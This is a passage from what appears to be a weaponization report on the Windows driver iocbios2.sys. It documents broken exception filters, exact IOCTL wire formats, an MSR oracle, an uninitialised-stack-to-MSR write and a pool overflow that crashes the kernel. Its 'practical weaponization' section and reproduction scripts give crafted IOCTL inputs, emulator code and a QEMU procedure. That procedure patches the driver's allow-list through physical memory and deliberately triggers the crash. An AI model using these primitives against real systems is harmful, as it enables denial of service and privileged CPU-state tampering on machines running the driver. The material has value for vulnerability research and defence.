| `0x89FF2430` | `IocWriteMsr` | caught; write fault → C0000001 | same; status forced to success | `0`, `Info=4` |
| `0x89FF2440` | `IocReadMsr`/`IocWriteMsr` in DPC | read fault → **uninit `Value` written**; write fault swallowed | same (caught), no system crash | `0`, `Info=4` |
| `0x89FF2444` | `IocReadMsr` in DPC | fault leaves slot 0 (sample memset); DPC still signals event | same | `0`, `Info=0x818` |
| `0x89FF244C`/`2458` | `IocReadPciConfig8` / `IocWritePciConfig8` (dead) | not reached (filter 0x34BC returns 0); would return 0x80010001 | exception escapes → **bugcheck 0x1E** if HAL faults | otherwise `0` / Info 8 or 4 |
| `0x89FF2450`/`2454`/`2460`/`2464` | `IocReadMappedPhysical` / `IocWriteMappedPhysical` (dead) | would return 0xC0000003, unmap mapping | exception escapes → **bugcheck 0x1E**; MmUnmapIoSpace skipped | success/size on normal path |
| `0x89FF2484`/`2488` | DPC port scopes (dead) | would set 0x80010001; KeSetEvent still runs | exception escapes at IRQL2 → bugcheck 0x1E; waiters stuck if caught | success/size |
| `0x89FF2018`/`201C` | DPC port-for-physical scopes (dead) + unprotected overflow | n/a for the overflow itself | DPC fault → bugcheck 0x1E; overflow fault happens in unprotected `IocRead/WritePhysicalBufferOnBsp` → still bugcheck 0x1E | success/size |

Exact `0x2420` wire format (METHOD_BUFFERED, code `0x89FF2420`, low 2 bits 0):
- `InputBufferLength` (`Options`) ≥ 0x0C; `OutputBufferLength` (`Length`) ≥ 8; gate `SeAuditPrivilege || SeSystemEnvironmentPrivilege`.
- Input bytes: `u32 MsrIndex @0`, bytes 4..11 (copied to local `MaxCount`, only index is used); index must be in the 46-entry allow-list.
- Output: first 8 bytes of the system buffer overwritten with MSR value (success) or `0x15` (fault). `IoStatus.Status=0`, `Information=8` regardless.

`0x2460` format: `u32 selector @0` (12 HPET bases), `u32 size @4`, Input ≥ 8, Output ≥ 8, gate; output `Information = size` (not clamped to OutputBufferLength), the dispatcher copies `size` bytes into the SystemBuffer. This is both the pool-overflow primitive and the potential dead-filter fault trigger.

`0x2450` format: `u32 selector @0` (0..11), `u32 size @4`, Input ≥ 8, Output ≥ size, gate; physical address = `(PCI config dword 0:0.0 @0x48 & 0x7FFFFF8000) + fixed_offset(selector)`, or the input qword masked if the HAL did not write the buffer. `IocReadMappedPhysical` copies `size` bytes into the system buffer. (No overflow because Output ≥ size.)

`0x2454` format: upon the verifier's dynamic selector test, `selector @0` (write path selectors 3,4,5,9,10,11), `size @4`, data from +8, Input ≥ size+8, Output ≥ 4; physical write via `IocWriteMappedPhysical`. `0x2464`: `selector @0` must be one of four `0xFED0x010` addresses, `size @4`, data +8, Input ≥ size+8, Output ≥ 4.

---

## 7. Practical weaponization and attack primitives

1. **Robust kernel DoS / crash oracle (bugcheck 0x1E) from a gate-holding caller.** The device SDDL allows everyone to open it; only *one* of `SeAuditPrivilege` (LUID 0x15) or `SeSystemEnvironmentPrivilege` (LUID 0x16) is required (gate verified by another agent). Service accounts / custom tokens with `SeAuditPrivilege` can reach all protected IOCTLs. A fault in a dead scope turns a recoverable driver error into `KeBugCheckEx(0x1E, ExceptionCode, ExceptionAddress, Information[0], Information[1])`. The most concrete fault inducible in the protected path is the `0x2460` large-`size` `memcpy_s` overflow crossing an unmapped nonpaged-pool page while inside `IocReadMappedPhysical` (or a hardware #MC/#PF on an absent mapped physical range). Even without a fault, the known `0x2460` `size=0x4000` overflow already crashes via pool corruption (0x50); the broken filter adds a path where the report is 0x1E and cleanup is skipped.
2. **Clean constant-time MSR-existence/fault oracle.** Enumerating the 46 allow-listed MSRs via `0x2420` reveals which indices `#GP` without any risk: a returned qword `0x15` with success means the CPU (or hypervisor) cannot read that MSR; normal values mean it can. This is useful for fingerprinting the CPU generation and for choosing an MSR that will fault in later `0x2420`/`0x2440`/`0x2444` operations. Because `0x2420` always reports success, naïve software cannot distinguish a fault from a real value of 0x15.
3. **Uninitialised-stack-to-MSR write via 0x2440.** With a read-faulting/write-accepting allowed MSR, `IocApplyMsrUpdateDpc` writes an uninitialised DPC-stack qword to the MSR on every selected CPU. In the emulator this is trivially controlled by stack contents (0xCC prefilled); on a real system the DPC stack contents are not directly user-controlled but contain stale kernel pointers/values. Impact ranges from corrupting power-management/HWP MSRs to, at worst, a privileged CPU-state write; only `0x2440` with `mask != ~0` takes the path, and the write must not itself fault.
4. **Information-leak correction / expectations.** The 0x2420 fault path leaks `0x15` (the gate-helper LUID), not original kernel stack data. Any exploit relying on 0x2420 for KASLR should use the `0x2444` LSTAR/KERNEL_GS_BASE leak instead. The 0x2440 DPC slot that holds a stale pointer (`rbx = DeviceExtension` at `rbp-0x70`) is *not* copied out by 0x2420.
5. **Cleanup side effects.** If an exception is ever handled above these functions (kernel debugger patch, future wrapper), the eight dead scopes skip their recovery: `MmUnmapIoSpace` is not called in both mapped-physical functions (leaking system PTEs), outer `ExAllocatePoolWithTag` blocks from `0x2454`/`0x2464` are not freed, and `KeSetEvent` is never reached in any DPC scope (the `KeWaitForSingleObject(Timeout=NULL)` caller hangs at PASSIVE indefinitely). In the normal no-handler case, the bugcheck makes the pool leak moot.
6. **What is not a primitive:** No nested-fault recursion or IRQL violation was found. The filters don't fault; `EXCEPTION_CONTINUE_SEARCH` is simply propagated. `ExceptionCode == 1` is not reachable from the protected instructions; there is no native user→driver exception-injection path for it. The exception record lives on the kernel stack built by `__C_specific_handler` (via `RtlDispatchException`), not in user memory. Redirecting the filter function pointer would require a kernel write (which the driver already gives elsewhere) and is not a new primitive by itself.

---

## 8. Dynamic proof: emulator and QEMU status

**Evidence status (what is proven vs reasoned):**

- **Dynamically proven in Unicorn (real driver code executes):** filter return values for `0xC0000005/0xC0000001/1/0`; `IocReadMsr` filter=1 handler returning `0xC0000001` and leaving `*Value` untouched; the `0x2420` output `0x15` with status 0/info 8 and the call-site alias `[rsp] == [rbp-0x80] == 0x15`; `IocWriteMappedPhysical` dead-filter path (filter returns 0, no handler/unmap) vs code=1 path (real handler executes, unmaps, returns `0xC0000003`); `0x2440` uninit-stack write `0xCCCC...` to MSR 0x300; `0x2018` cached overflow (`5120` bytes past a `0xC00` mapping); `0x2444` disallowed-index read with overwritten success status.
- **Statically proven from the PE and ntoskrnl 19041.1 (matching PDB):** the 10-scope `.pdata/.xdata` map and filter RVAs; `__C_specific_handler` filter-return semantics; `KiExceptionDispatch` `PreviousMode = CS&1`; `KiDispatchException` kernel path leading to `KeBugCheckEx(0x1E, ExceptionCode, ExceptionAddress, Info0, Info1)`; no outer `__C_specific_handler` frame covering the driver call path in `IopXxxControlFile`/`IopSynchronousServiceTail`/`IopCallDriverReference`/`IofCallDriver`/`NtDeviceIoControlFile`; `HalGetBusDataByOffset` bus/slot/offset validation path; absence of `IN` instructions and CPL0 `OUT` non-faulting behavior.
- **Hardware/model-dependent (reasoned, not proven on this host):** which of the 46 allowed MSRs actually `#GP` on a given Intel/AMD CPU; whether a mapped absent physical address produces #PF/#MC; whether the `0x2460` 1 MiB overflow crosses an unmapped pool page inside `memcpy_s` (QEMU run may show 0x1E or a later pool bugcheck); which PCI BAR/config value a real chipset returns at 0x48 and whether a mapped base faults.
- **QEMU TCG limitation:** QEMU 11.1.2 returns 0 for unknown MSRs, so a faulting allowed MSR is not observable on stock QEMU without patching the allow-list to an APIC MSR (this is what `exc_test.c` does) or using real hardware.

### 8.1 Unicorn proof (fully reproducible)

Files: `seh_emu.py`, `ioc_emu.py` (copy of `src/ioc_emu.py` with `DRIVER` pointed at `target/iocbios2.sys`), `emulator_exception_proof.txt`.

```
cd weaponization/exception-filter-bugs
python3 seh_emu.py | tee emulator_exception_proof.txt
```

Output:

```text
=== 1. Real filter bodies on ExceptionCode ===
  IocFilterExceptionCodeOne_3482 0x140003482: 0xc0000005->0, 0xc0000001->0, 0x1->1, 0x0->0
  IocFilterExceptionCodeOne_349F 0x14000349f: 0xc0000005->0, 0xc0000001->0, 0x1->1, 0x0->0
  IocFilterExceptionCodeOne_34BC 0x1400034bc: 0xc0000005->0, 0xc0000001->0, 0x1->1, 0x0->0

=== 2. 0x2420: real RDMSR #GP -> filter=1 handler -> 0x15 leak ===
  trapped at RDMSR rip=0x1400013e9 rcx=0x606 rsp=0x7ff0001ff6f0
  after resume@handler: status=0x0 info=0x8 out=1500000000000000
  at call IocReadMsrToBuffer: rsp=0x7ff0001ff740 [rsp]=0x15 [rbp-0x80]=0x15

=== 3. Broken filter on memcpy_s fault in IocWriteMappedPhysical ===
  ExceptionCode=0xc0000005: filter_ret=0 handler_ran=False rax=0x0 unmaps 0->0 ret_after_call=0x1400011ab
  ExceptionCode=0x1: filter_ret=1 handler_ran=True rax=0xc0000003 unmaps 0->1 ret_after_call=0x1400011ab

=== 4. IocReadMsr constant-filter handler: direct test ===
  trapped at RIP=0x1400013e9; value before=0xdeadbeefcafebabe
  handler ran -> rax=0xc0000001 value after=0xdeadbeefcafebabe
```

What this demonstrates:
- Real filter bodies are executed (not Python models): `0xC0000005 → 0` and `1 → 1`.
- The real `RDMSR`-fault handler path: with the filter=1 scope, execution resumes at `0x1400013FC`, returns `0xC0000001`, and `0x2420` emits `0x15` with `Status=0`, `Information=8`; a call-site breakpoint confirms `Src` equals `[rbp-0x80] = 0x15`.
- Real broken-filter behavior: trapping at the `memcpy_s` thunk inside `IocWriteMappedPhysical`, running the real `IocFilterExceptionCodeOne_3482` filter with `0xC0000005` yields `0`; the handler target `0x1400011AD` is not selected (and `MmUnmapIoSpace` is never called). If the exception code is changed to `1`, the filter returns `1`, the real handler body runs, calls `MmUnmapIoSpace` (unmap count 0→1) and returns `0xC0000003`. This isolates the bug to the filter value, not the handler body.

Script extras:
- `scope_table.py`/`scope_table.txt`: prints every `.pdata`/`.xdata` scope and disassembles its instructions.
- `fat16_put.py`, `fat16_read.py`: helpers for the WinPE FAT16 data disk.

### 8.2 QEMU WinPE run (optional kernel check)

`exc_test.c` / `exc_test.exe` is a non-crashing probe (then a deliberate 0x2460 trigger). It:
1. Enables `SeAuditPrivilege`/`SeSystemEnvironmentPrivilege`, loads `iocbios2` if needed.
2. Scans physical RAM via `PhysHelper` 0x800 for the 20-byte allow-list prefix `10 00 00 00 35 00 00 00 8b 00 00 00 ce 00 00 00 50 01 00 00`.
3. Patches the first allow-list entry from `0x10` to `0x800` (MSR_APIC_START) via `0x248C`+`0x201C`, then calls `0x2420(0x800)` and prints the 8-byte output. On QEMU TCG `RDMSR 0x800` raises `#GP` when the local APIC is not in x2APIC mode; expected output is `1500000000000000` — a real-kernel confirmation that the fault path emits `0x15`. It restores `0x10` afterwards.
4. Triggers `0x2460` with `selector=0xFED00000`, `size=0x100000`, `InputLength=8`, `OutputLength=8`, aiming to make `memcpy_s` write 1 MiB into an 8-byte SystemBuffer and page-fault inside `IocReadMappedPhysical`; expected result if a page fault occurs inside the copy is bugcheck `0x1E`.

QEMU command used (short QMP socket path because macOS Unix-socket paths are limited to 104 chars):

```sh
cd weaponization/exception-filter-bugs
cp boot/iocdata_base.raw iocdata_run.raw
python3 fat16_put.py iocdata_run.raw "IOCEXP  EXE" exc_test.exe
# run 1 used -cpu max; run 2 used -cpu max,x2apic=off
qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=iocdata_run.raw,format=raw,if=ide,index=0 \
  -cdrom ../dynamic-qemu-runner/build/winpe_exp.iso -boot d \
  -display none -monitor none -no-reboot -net none \
  -qmp unix:/tmp/exc_qmp.sock,server,nowait
```

`winpe_exp.iso`'s `startnet.cmd` copies `IOCEXP.EXE` from the FAT data disk and loads `PhysHelper`; output goes to `HAVOC.TXT` on the data disk.

**QEMU run 1 (completed; `qemu_run1_havoc.txt`, `qemu_run1_bsod.ppm`, `qemu_run1_bsod_crop.png`):** `-cpu max`, physical scan of `0x100000..0x40000000` (1 GiB) did not locate the 46-dword allow-list pattern, so the `0x800` APIC-MSR patch test was skipped (`candidate PA=0x0`). The exe printed `TRIGGER 0x2460 phys=0xFED00000 len=0x100000 inlen=8 outlen=8` and the VM immediately reached a blue screen: OCR of the screendump gives **`Stop code: PAGE FAULT IN NONPAGED AREA`** (bugcheck 0x50). This confirms the 1 MiB `0x2460` write into an 8-byte SystemBuffer crashes the kernel, but the stop code is 0x50 (page-fault/memory-manager path), not the dead-filter 0x1E. It does not by itself demonstrate the exception-filter escape.

**QEMU run 2 (completed; `qemu_run2_havoc.txt`, `qemu_run2_bsod.ppm`, `qemu_run2_ocr.txt`):** `-cpu max,x2apic=off` (so QEMU's `helper_rdmsr` raises `#GP` for APIC MSRs in `0x800..0x8FF` when not in x2APIC mode), scanning `0x40000000..0x80000000` then `0x100000..0x40000000` at page-offset `0x1A0` and verifying all 46 dwords, then patching the allow-list entry to `0x800` and calling `0x2420(0x800)`. Result: many `PhysHelper` 0x800 1 MiB reads returned failure (e.g., every other 64 MiB region plus scattered chunks); the allow-list page was not found (`candidate PA=0x0`), so the QEMU `0x2420(0x800)` test was skipped again. The 0x2460 `size=0x100000` trigger again produced Stop code `PAGE FAULT IN NONPAGED AREA` (0x50). **Remaining gap:** a real-kernel observation of the 0x15 sentinel on QEMU requires a more reliable driver-image physical locator (or real hardware); the emulator + ntoskrnl disassembly prove the mechanism. Both QEMU runs were stopped after screenshot capture.

---

## 9. Risks, assumptions, Windows-version and mitigation notes

- **Version-specific RVAs.** All driver addresses are for `iocbios2.sys` 6.5.4.1 (SHA-256 above); the ntoskrnl instructions are for Windows 10 build 19041.1. The mechanism (filter return value 0 = continue search; `PreviousMode = CS&1`; bugcheck 0x1E in `KiDispatchException`) is standard x64 Windows, but exact nuisance differs on other builds; verify `KiDispatchException` path per build.
- **Exception-code mapping.** On Windows, `#GP` (RDMSR/WRMSR unsupported) and `#PF` both deliver `ExceptionCode = 0xC0000005`; the filters reject all of them. If a CPU/platform delivers #MC as a different exception code, it is still not 1, so still rejected.
- **`0x15` constant leak assumption.** It depends on the exact call path: `0x2420` must pass the gate (`IocCallerHasAuditOrEnvironmentPrivilege` called before `IocMsrIndexIsAllowed` and `IocReadMsrToBuffer`) and the compiler must spill LUIDs into the home slot (verified in the actual binary). `0x2424`/`0x2430`/`0x2440`/`0x2444` do not use `IocReadMsrToBuffer` and have different stack/output behavior.
- **QEMU TCG MSR behavior.** QEMU implements 46 allow-list entries as readable (unknown ones return 0), so `0x2420` cannot #GP on stock QEMU; the patched-allow-list APIC test or real hardware is needed to exercise the fault. In the QEMU run, `-cpu max` may or may not enable x2APIC; if x2APIC is active, `0x800` returns a value instead of faulting (the test is still safe and prints the bytes).
- **Fault inducibility.** `0x2460` overflow hitting an unmapped page inside `memcpy_s` is heap-layout dependent; existing 0x4000 crash is after-copy corruption (0x50), not the dead-filter fault. `0x2450`/`0x2454` mapped physical reads/writes usually access valid MMIO/RAM and return 0xFF/accept writes; a hardware MCE/#PF is platform-dependent. `IocReadPciConfig8`/`IocWritePciConfig8` and DPC `__outbyte` scopes are essentially unfaultable for normal attacker arguments. So the broken filters give a *reliable crash only when a fault is already inducible*; the MSR-side bugs are deterministic but do not crash.
- **Security boundary / privileges.** Device SDDL lets everyone open the device; `0x2420` and most protected paths require `SeAuditPrivilege` or `SeSystemEnvironmentPrivilege` in the caller token. So this is a service-account/admin-to-kernel DoS and oracle, consistent with the package's existing weak-gate finding.
- **Mitigations.** HVCI/W^X and driver blocklist currently do not stop the driver (another agent's finding: no blocklist entry, HVCI-clean). KASLR is not defeated by 0x2420's 0x15; use 0x2444 LSTAR leak. The filter bug is a robustness/DoS/oracle issue rather than a direct RIP-control primitive.
- **Status-forging.** Because the dispatcher forces `Status=0`/`Information` after many paths, a fault can look like success; any caller that assumes a full-size buffer is initialized must account for the 0x15 sentinel/uninit tail.

---

## 10. New/corrected findings checklist (with evidence)

1. Complete 10-scope SEH table and the three shared dead filter RVAs (`0x3482`/`0x349F`/`0x34BC`); all 8 non-MSR scopes dead; only `IocReadMsr`/`IocWriteMsr` use working `filter=1`. Evidence: `scope_table.txt`, PE `.pdata/.xdata`, Unicorn filter execution.
2. `0x2420` fault path leaks **constant `0x15`**, not arbitrary stack/KASLR data: exact alias of `IocReadMsrToBuffer`'s `Src` with the dispatcher home slot written by `IocCallerHasAuditOrEnvironmentPrivilege` (`0x15`/`0x16` LUID spill). Evidence: disassembly at `0x73dc..0x73fc` + `0x7298..0x72bd`, `seh_emu.py` breakpoint, `emulator_exception_proof.txt`. This corrects the prior “kernel stack disclosure / KASLR” description.
3. Ring-0 escape path for dead filters traced in ntoskrnl 19041.1: `KiExceptionDispatch` (`PreviousMode=CS&1`) → `RtlDispatchException` (`__C_specific_handler` returns `ExceptionContinueSearch` on filter=0) → `KiDispatchException` kernel branch → `KeBugCheckEx(0x1E, ExceptionCode, ExceptionAddress, Info0, Info1)`; no outer handler on `IocDispatchDeviceControl`/`IopXxxControlFile`/`IopSynchronousServiceTail`/`IopCallDriverReference`/`IofCallDriver` path. Evidence: `ntoskrnl` RVAs `0x3AF740`, `0x2CCC50`, `0x40507F..0x4050BC`, `0x3790B0`, `.pdata` scope analysis.
4. `0x2440` uninitialised-stack-to-MSR write on faulting RDMSR (independent reproduction; emulator stack prefilled 0xCC → `IocWriteMsr(0x300, 0xCCCC...`). Related to the 0x2420 uninitialised slot behavior.
5. `0x2018` cached-mode `>0xC00` mapping overflow (independent reproduction; `0x248C` sets cached physical, `0x2018` size=0x2000 writes 5120 bytes beyond a 0xC00 `MmMapIoSpace`, in addition to the known 0x201C overflow).
6. `0x2444` status/validation bug (disallowed slot sets status then is overwritten by success/info0x818 while still issuing RDMSR; emulator slot 0/1/2 read from non-allowlisted `0xC0000082`, `0xC0000081`, `0xDEADBEEF` with returned status 0).
7. Clarified faultability of the other six dead scopes: DPC scopes only guard CPL0 `OUT` (no `IN` in driver; `0x2484` is an OUT-only echo), PCI-config scopes guard HAL accesses that cannot fault for reachable bus/slot/offset arguments; the mapped-physical scopes are the only practical dead-filter crash surface (notably 0x2460 big-size overflow or bad mapped physical).
8. `0x2460`/`0x2450`/`0x2454`/`0x2464` exact wire formats and caller/selector tables; `0x2018`/`0x2444` layouts; note `0x2460` `Information = size` is not clamped to OutputBufferLength (I/O manager copy consequence flagged by ioctl-cartographer).

---

## 11. Reproduction quick reference

```sh
# all commands from weaponization/exception-filter-bugs
python3 seh_emu.py | tee emulator_exception_proof.txt      # filter + 0x2420 + mapped-mem fault
python3 - <<'PY'
import struct, sys; sys.path.insert(0,'.')
from ioc_emu import Emu
e=Emu(); e.write(0x7FF000000000, b'\xCC'*0x200000)       # prefilled stack (optional)
e.readmsr_hook=lambda idx:(None,0xC0000001)
r=e.dispatch(0x89FF2420, struct.pack('<I',0x606)+b'\0'*8, 8, inlen=12)
print(r['status'], r['info'], r['out'].hex())             # 0 0x8 1500000000000000
PY
# 0x2440 uninitialised-to-MSR:
python3 - <<'PY'
import struct, sys; sys.path.insert(0,'.')
from ioc_emu import Emu, STACK_BASE, STACK_SIZE
e=Emu(); e.write(STACK_BASE,b'\xCC'*STACK_SIZE)
e.readmsr_hook=lambda idx:(None,0xC0000001)
e.writemsr_hook=lambda i,v:(e.logs.append(('W',i,v)) or 0)
inp=struct.pack('<IQQQ',0x300,1,0,0x1111222233334444)
e.dispatch(0x89FF2440, inp, 4, inlen=28)
print([x for x in e.logs if x[0]=='W'])                 # IocWriteMsr 0x300 0xCCCCCCCCCCCCCCCC
PY
```

For QEMU, inject `exc_test.exe` as `IOCEXP.EXE` into a copy of `boot/iocdata_base.raw` with `fat16_put.py`, boot `../dynamic-qemu-runner/build/winpe_exp.iso` (see §8.2), then read `HAVOC.TXT`/screenshot. `ntkrnlmp_19041_1.pdb` + `pdb_publics.txt` are included for the ntoskrnl RVAs; `ntoskrnl` is NOT required to reproduce the emulator proofs.
